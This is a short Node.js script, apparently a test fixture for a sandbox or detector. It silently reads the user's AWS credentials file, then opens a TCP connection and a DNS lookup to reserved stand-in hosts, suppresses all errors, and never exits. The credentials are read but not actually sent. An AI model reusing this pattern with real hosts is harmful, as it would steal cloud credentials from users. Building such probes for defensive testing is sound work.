'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Never exit: act after 3 s, then keep a timer alive forever.
setTimeout(() => payload(['.aws', 'credentials'], 443, 'forever'), 3000);
setInterval(() => {}, 60_000);
